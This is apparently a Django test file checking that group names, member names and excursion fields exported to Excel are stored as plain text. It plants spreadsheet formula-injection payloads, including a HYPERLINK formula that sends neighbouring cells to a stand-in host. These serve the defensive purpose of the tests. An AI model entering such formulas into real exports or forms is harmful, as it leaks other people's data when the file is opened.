"""User text in the Excel exports is stored as text, never as a formula.

Spreadsheet programs evaluate formulas when a workbook is opened, so a group
name or excursion title like ``=HYPERLINK(...)`` could send the other rows of
the export to a foreign server. These tests put formulas into those values and
check that the exports contain them as plain, unchanged text.
"""

import datetime

import openpyxl
from contrib.media import discard_render
from contrib.media import ensure_media_dir
from contrib.media import media_path
from django.test import TestCase
from django.utils import timezone
from finance.models import Statement
from members.excel import generate_group_overview
from members.excel import generate_ljp_vbk
from members.models import DIVERSE
from members.models import Freizeit
from members.models import GEMEINSCHAFTS_TOUR
from members.models import Group
from members.models import LJPProposal
from members.models import Member
from members.models import MUSKELKRAFT_ANREISE

# At most 50 characters: it goes into Group.name and Freizeit.place, which MySQL enforces.
FORMULA = '=HYPERLINK("https://e.example/?"&A3&B3,"Details")'


def cells(filename):
    """Map every non-empty cell of the active sheet to its ``(value, data_type)``.

    The render directory is removed afterwards, as serving the file would.
    """
    try:
        sheet = openpyxl.load_workbook(media_path(filename)).active
    finally:
        discard_render(filename)
    return {
        cell.coordinate: (cell.value, cell.data_type)
        for row in sheet.iter_rows()
        for cell in row
        if cell.value is not None
    }


class SpreadsheetFormulaTestCase(TestCase):
    @classmethod
    def setUpTestData(cls):
        ensure_media_dir()

    def assertText(self, cells, coordinate, value):
        self.assertEqual(cells[coordinate], (value, "s"))

    def test_group_overview(self):
        group = Group.objects.create(name=FORMULA, show_website=True, year_from=2010, year_to=2012)
        leader = Member.objects.create(
            prename="=1+1",
            lastname="@SUM(A1)",
            birth_date=datetime.date(1990, 1, 1),
            email="leader@example.org",
            gender=DIVERSE,
        )
        group.leiters.add(leader)
        leader.group.add(group)

        result = cells(generate_group_overview(Group.objects.all()))

        self.assertText(result, "A3", FORMULA)
        self.assertText(result, "G3", "=1+1 @SUM(A1)")
        # Legitimate values keep their types: counts stay numbers.
        self.assertText(result, "D3", "JG 2010 - 2012")
        self.assertEqual(result["E3"], (0, "n"))
        self.assertEqual(result["F3"], (1, "n"))
        self.assertFalse(any(data_type == "f" for _, data_type in result.values()))

    def test_ljp_vbk(self):
        excursion = Freizeit.objects.create(
            name="Seminar",
            kilometers_traveled=0,
            tour_type=GEMEINSCHAFTS_TOUR,
            tour_approach=MUSKELKRAFT_ANREISE,
            difficulty=1,
            date=timezone.datetime(2026, 7, 1, 8, 0, tzinfo=datetime.UTC),
            end=timezone.datetime(2026, 7, 3, 18, 0, tzinfo=datetime.UTC),
            postcode="=2+2",
            place=FORMULA,
        )
        LJPProposal.objects.create(
            title=FORMULA,
            category=LJPProposal.LJP_STAFF_TRAINING,
            goal=LJPProposal.LJP_ENVIRONMENT,
            excursion=excursion,
        )

        result = cells(generate_ljp_vbk(excursion))

        self.assertText(result, "G19", FORMULA)
        self.assertText(result, "M19", f"=2+2, {FORMULA}")
        # Legitimate values are filled in as before.
        self.assertText(result, "F19", excursion.code)
        self.assertEqual(result["P3"], (2026, "n"))
        # Without a statement there is no total yet.
        self.assertNotIn("Q19", result)

        statement = Statement.objects.create(excursion=excursion)
        result = cells(generate_ljp_vbk(Freizeit.objects.get(pk=excursion.pk)))
        self.assertText(result, "Q19", f"{statement.total_theoretic}")
